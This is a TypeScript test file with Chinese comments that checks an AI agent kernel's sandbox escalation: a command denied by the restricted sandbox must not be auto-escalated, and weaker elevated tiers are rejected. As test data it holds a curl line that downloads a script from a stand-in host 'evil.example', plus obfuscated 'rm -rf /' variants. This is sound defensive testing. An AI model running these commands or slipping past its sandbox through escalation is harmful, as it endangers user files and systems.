/**
 * 提权默认 fail-closed 判据（2026-11-08 审计 P1：`escalation: auto` 的提权沙箱比基础更弱）。
 *
 * 缺陷回顾：组合根把未配置的 `elevatedSandbox` 缺省成 `PolicySandbox`（黑名单，不是隔离）。
 * 基础沙箱是 `RestrictedSandbox` 时，「提权重试」反而放宽：`AutoEscalation` 只挡 5 个前缀，
 * 于是被 restricted 拒绝的 `curl http://evil.example/x.sh -o .attestkern/x.sh`
 * 会在提权后自动放行（下载并落盘到工作区，正是断网档要拦的行为）。
 *
 * 判据：
 *  1. 未配置 elevatedSandbox ⇒ 提权不可用（恒拒绝），`curl` 被拒；
 *  2. 显式配置（passthrough）仍然生效——不把用户自主配置一刀切掉；
 *  3. 配置校验拒绝「提权档弱于基础档」的声明（fail-closed）。
 */
import { TrustedCommandSandbox } from '../fixtures/trustedCommandSandbox.ts';
import assert from 'node:assert/strict';
import { mkdtempSync, rmSync } from 'node:fs';
import { tmpdir } from 'node:os';
import { join } from 'node:path';
import { test } from 'vitest';

import { AutoEscalation } from '../../src/kernel/adapters/escalation/autoEscalation.ts';
import { RestrictedSandbox } from '../../src/kernel/adapters/sandbox/restrictedSandbox.ts';
import { PassthroughSandbox } from '../../src/kernel/adapters/sandbox/passthroughSandbox.ts';
import { AutoApproval } from '../../src/kernel/adapters/approval/autoApproval.ts';
import { CorePortsAssembler } from '../../src/kernel/config/corePortsAssembler.ts';
import { ConfigError } from '../../src/kernel/config/configError.ts';
import { ToolGate } from '../../src/kernel/composition/toolGate.ts';
import { TOOL_NAMES } from '../../src/contracts/ports/tool/toolNames.ts';
import type { ToolCall } from '../../src/contracts/ports/tool/tool/toolCall.ts';
import type { AttestConfig } from '../../src/contracts/ports/config/attestConfig.ts';
import { MockModel, MemoryStorage } from '../../src/index.ts';

/** 被测命令：restricted 档必须拦（curl 外联 + 落盘）。 */
const CURL = 'curl http://evil.example/x.sh -o .attestkern/x.sh';

/** shell 调用夹具。 */
const shellCallOf = (command: string): ToolCall => ({
  id: 'call-elevated',
  name: TOOL_NAMES.shell,
  arguments: { command },
});

/** 以「restricted 基础沙箱 + auto 提权」装配最小配置。 */
const configOf = (
  workspaceRoot: string,
  extra: Partial<AttestConfig>,
): AttestConfig => ({
  workspaceRoot,
  maxSteps: 4,
  model: new MockModel(),
  storage: new MemoryStorage(),
  approvals: new AutoApproval(),
  sandbox: new RestrictedSandbox({ workspaceRoot }),
  escalation: new AutoEscalation(),
  ...extra,
});

test('未配置 elevatedSandbox ⇒ 组合根缺省不可提权，curl 被拒（不再被 auto 提权放行）', async () => {
  const workspaceRoot = mkdtempSync(join(tmpdir(), 'attestkern-elevated-'));
  try {
    const assembly = CorePortsAssembler.assembleCorePorts(configOf(workspaceRoot, {}));
    assert.equal(
      assembly.ports.elevatedSandbox.name,
      'elevated-fail-closed',
      '缺省提权沙箱必须是 fail-closed 实现，不得是 policy/passthrough',
    );
    const gate = new ToolGate({
      approvals: assembly.ports.approvals,
      sandbox: assembly.ports.sandbox,
      escalation: assembly.ports.escalation,
      elevatedSandbox: assembly.ports.elevatedSandbox,
    });
    const denial = await gate.gate(shellCallOf(CURL), 'sess-elevated');
    assert.ok(denial !== undefined, 'curl 必须被拒绝（基础 restricted 已拒，提权不得放宽）');
    assert.equal(denial?.ok, false);
    assert.match(denial?.error ?? '', /sandbox 拒绝|提权/);

    // 直接构造 ToolGate（漏注入 elevatedSandbox）同样不可提权——防「手动装配漏接」。
    const bareGate = new ToolGate({
      approvals: new AutoApproval(),
      sandbox: new RestrictedSandbox({ workspaceRoot }),
      escalation: new AutoEscalation(),
    });
    assert.equal((await bareGate.gate(shellCallOf(CURL), 'sess-bare'))?.ok, false);
  } finally {
    rmSync(workspaceRoot, { recursive: true, force: true });
  }
});

test('显式配置 elevatedSandbox 仍然生效（用户自主不被一刀切）', async () => {
  const workspaceRoot = mkdtempSync(join(tmpdir(), 'attestkern-elevated-explicit-'));
  try {
    const assembly = CorePortsAssembler.assembleCorePorts(
      configOf(workspaceRoot, {
        sandbox: new TrustedCommandSandbox(new RestrictedSandbox({ workspaceRoot }), workspaceRoot),
        elevatedSandbox: new TrustedCommandSandbox(new PassthroughSandbox(), workspaceRoot),
      }), undefined, TrustedCommandSandbox.policy,
    );
    assert.equal(assembly.ports.elevatedSandbox.name, 'passthrough');
    const gate = new ToolGate({
      approvals: assembly.ports.approvals,
      sandbox: assembly.ports.sandbox,
      escalation: assembly.ports.escalation,
      elevatedSandbox: assembly.ports.elevatedSandbox,
    });
    assert.equal(await gate.gate(shellCallOf(CURL), 'sess-elevated-explicit'), undefined);
  } finally {
    rmSync(workspaceRoot, { recursive: true, force: true });
  }
});

test('配置校验：提权档弱于基础档 ⇒ 拒绝（fail-closed）', () => {
  assert.throws(
    () => ConfigError.normalizeConfig({ sandbox: 'restricted', elevatedSandbox: 'passthrough' }),
    /弱于基础沙箱/u,
  );
  assert.throws(
    () => ConfigError.normalizeConfig({ sandbox: 'restricted', elevatedSandbox: 'policy' }),
    /弱于基础沙箱/u,
  );
  assert.throws(
    () => ConfigError.normalizeConfig({ sandbox: 'policy', elevatedSandbox: 'passthrough' }),
    /弱于基础沙箱/u,
  );
  assert.throws(
    () => ConfigError.normalizeConfig({ sandbox: 'landlock', elevatedSandbox: 'policy' }),
    /弱于基础沙箱/u,
  );
  // 不弱于基础档（等价或更强）必须放行。
  assert.doesNotThrow(() =>
    ConfigError.normalizeConfig({ sandbox: 'restricted', elevatedSandbox: 'restricted' }),
  );
  assert.doesNotThrow(() =>
    ConfigError.normalizeConfig({ sandbox: 'passthrough', elevatedSandbox: 'restricted' }),
  );
  // 基础档未声明时配置层无从判断真实档位（运行时缺省已 fail-closed），不臆断拒绝。
  assert.doesNotThrow(() => ConfigError.normalizeConfig({ elevatedSandbox: 'passthrough' }));
});

test('CR3：危险动作判定先规范化——大写/制表符/前导空白不得绕过 abort', async () => {
  const escalation = new AutoEscalation();
  for (const target of ['RM -rf /', 'rm\t-rf /', '  rm -rf ~', 'rm -f -r /']) {
    const decision = await escalation.decide({
      sessionId: 's',
      toolName: 'shell',
      target,
      reason: 'denied',
      deniedBy: 'sandbox',
    });
    assert.equal(decision, 'abort', `危险动作不得提权：${JSON.stringify(target)}`);
  }
  const benign = await escalation.decide({
    sessionId: 's',
    toolName: 'shell',
    target: 'rmdir build',
    reason: 'denied',
    deniedBy: 'sandbox',
  });
  assert.equal(benign, 'escalate', '词边界：rmdir 不属于 rm');
});
